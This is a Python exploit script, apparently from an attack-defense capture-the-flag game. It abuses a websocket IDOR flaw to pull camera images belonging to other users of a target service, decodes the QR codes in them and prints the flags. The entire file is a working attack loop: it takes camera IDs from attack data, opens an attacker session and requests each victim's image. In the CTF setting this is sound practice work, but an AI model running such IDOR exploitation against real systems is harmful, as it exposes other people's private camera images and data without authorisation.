#!/usr/bin/env python3
import sys

from common import PORT, attacker_session, decode_qr, get_attack_data, websocket_camera_image


def exploit_ws_idor(host: str, token: str, camera_id: int):
    try:
        image = websocket_camera_image(host, token, camera_id)
    except Exception:
        return None
    return decode_qr(image) or None


def main():
    if len(sys.argv) < 2:
        print("usage: ws_idor.py <target_host> [camera_id ...]", file=sys.stderr)
        return 2
    target = sys.argv[1]
    base = f"http://{target}:{PORT}"
    if len(sys.argv) > 2:
        camera_ids = sys.argv[2:]
    else:
        camera_ids = [
            entry["camera_id"]
            for entry in get_attack_data(target)
            if entry.get("camera_id") is not None
        ]
    if not camera_ids:
        print("no camera_id values in attack data", file=sys.stderr)
        return 1
    token = attacker_session(base)
    for value in camera_ids:
        try:
            camera_id = int(value)
        except (TypeError, ValueError):
            continue
        flag = exploit_ws_idor(target, token, camera_id)
        if flag:
            print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
